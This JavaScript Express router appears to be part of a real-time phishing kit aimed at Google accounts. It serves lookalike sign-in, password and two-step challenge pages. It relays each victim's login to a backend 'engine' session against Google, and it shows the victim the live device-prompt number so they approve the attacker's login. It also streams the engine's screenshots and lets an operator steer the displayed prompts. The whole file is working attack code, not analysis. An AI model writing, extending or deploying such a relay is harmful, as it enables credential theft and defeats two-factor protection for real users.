'use strict';

const express = require('express');
const { one } = require('../db');
const steps = require('../steps');
const steer = require('../steer');
const screens = require('../screens');
const views = require('../views');

const router = express.Router();
const ah = (fn) => (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);

const MODES = new Set([
  'method', 'code', 'totp', 'backup', 'recovery_email', 'recovery_phone',
  'device', 'skip', 'unknown',
]);

const ENGINE_URL = () => (process.env.ENGINE_URL || '').replace(/\/$/, '');
const engineHeaders = () => (process.env.ENGINE_KEY ? { 'x-engine-key': process.env.ENGINE_KEY } : {});
const digits = (v) => String(v || '').replace(/\D/g, '').slice(0, 2);

async function requireAuth(req, res, next) {
  try {
    if (req.session.stage !== 'done') return res.redirect('/');
    const user = await one('SELECT id, email, name FROM users WHERE id = $1', [req.session.uid]);
    if (!user) return res.redirect('/');
    req.user = user;
    next();
  } catch (err) {
    next(err);
  }
}

const hint = (req) => ({
  masked: req.session.masked || '',
  suffix: digits(req.session.number),
});

/* Ask the engine for Google's live pair. Never falls back to the override. */
async function liveNumber(req) {
  const sid = req.session.engineSid;
  if (!sid || !ENGINE_URL()) return digits(req.session.number);

  try {
    const r = await fetch(`${ENGINE_URL()}/sessions/${sid}/number`, {
      headers: engineHeaders(),
      signal: AbortSignal.timeout(15_000),
    });
    if (!r.ok) return digits(req.session.number);

    const j = await r.json().catch(() => ({}));
    const num = digits(j.number);
    if (num) req.session.number = num;
    return num || digits(req.session.number);
  } catch {
    return digits(req.session.number);
  }
}

router.get(
  '/',
  ah(async (req, res) => {
    if (req.session.stage === 'done') return res.redirect('/account');
    res.send(
      views.signInPage({
        csrf: res.locals.csrf,
        error: req.query.e,
        email: req.query.u || req.session.email || '',
      })
    );
  })
);

router.get(
  '/password',
  ah(async (req, res) => {
    const email = String(req.query.u || req.session.email || '');
    if (!email) return res.redirect('/');
    req.session.email = email;
    res.send(
      views.passwordPage({ csrf: res.locals.csrf, error: req.query.e, email, name: req.query.n || '' })
    );
  })
);

router.get(
  '/challenge',
  ah(async (req, res) => {
    let mode = String(req.query.m || '');

    /* No mode given: ask the engine what Google is showing and go there. */
    if (!mode) {
      try {
        const out = await steps.refresh(req);
        const target = out?.next || '/';
        if (target !== '/challenge') return res.redirect(target);
      } catch (err) {
        console.error('[challenge] refresh failed:', err.message);
      }
      mode = 'method';
    }

    if (!MODES.has(mode)) mode = 'method';

    if (mode === 'device') {
      /* Google first. Only a blank page falls through to the override. */
      let number = await liveNumber(req);

      if (!number) {
        try {
          const out = await steps.refresh(req);
          number = digits(req.session.number);
          if (out?.next && !String(out.next).startsWith('/challenge')) return res.redirect(out.next);
        } catch (err) {
          console.error('[challenge] number read failed:', err.message);
        }
      }

      if (!number) number = digits(await steer.getSuffix(req.session.id).catch(() => ''));

      if (number) {
        req.session.number = number;
        steer.setSuffix(req.session.id, number).catch(() => {});
      }

      return res.send(
        views.challengePage({
          csrf: res.locals.csrf,
          error: req.query.e,
          mode: 'device',
          suffix: number,
          masked: req.session.masked || '',
        })
      );
    }

    const options = Array.isArray(req.session.options) ? req.session.options : [];

    res.send(
      views.challengePage({
        csrf: res.locals.csrf,
        error: req.query.e,
        mode,
        options,
        denied: req.query.denied || '',
        ...hint(req),
      })
    );
  })
);

/* Polled by the phone page. Always asks Google, always overwrites. */
router.get(
  '/api/number',
  ah(async (req, res) => {
    res.set('cache-control', 'no-store');
    const number = await liveNumber(req);
    if (number) steer.setSuffix(req.session.id, number).catch(() => {});
    res.json({ number });
  })
);

router.get(
  '/captcha',
  ah(async (req, res) => {
    res.send(views.captchaPage({ csrf: res.locals.csrf }));
  })
);

router.get('/denied', (req, res) => res.send(views.deniedPage()));
router.get('/blocked', (req, res) => res.send(views.blockedPage()));

router.get(
  '/notice',
  ah(async (req, res) => {
    const { notice_text: text } = await steer.settings().catch(() => ({ notice_text: '' }));
    res.send(views.noticePage({ text }));
  })
);

router.get('/passkey', (req, res) => res.send(views.passkeyPage()));

router.get(
  '/signup',
  ah(async (req, res) => {
    res.send(
      views.signupPage({
        csrf: res.locals.csrf,
        error: req.query.e,
        email: req.query.u || '',
        name: req.query.n || '',
      })
    );
  })
);

router.get('/account', requireAuth, (req, res) => {
  res.send(views.accountPage({ csrf: res.locals.csrf, user: req.user }));
});

router.get(
  '/api/engine-shot',
  ah(async (req, res) => {
    const sid = req.session.engineSid;
    if (!sid) return res.status(404).end();

    try {
      const r = await fetch(`${ENGINE_URL()}/sessions/${sid}/screenshot`, {
        headers: engineHeaders(),
        signal: AbortSignal.timeout(15_000),
      });
      if (!r.ok) return res.status(r.status).end();
      res.set('cache-control', 'no-store');
      res.type('png').send(Buffer.from(await r.arrayBuffer()));
    } catch {
      res.status(504).end();
    }
  })
);

router.get('/api/screens', (req, res) => {
  res.json(screens.LIST.map(({ id, label, path }) => ({ id, label, path })));
});

module.exports = router;
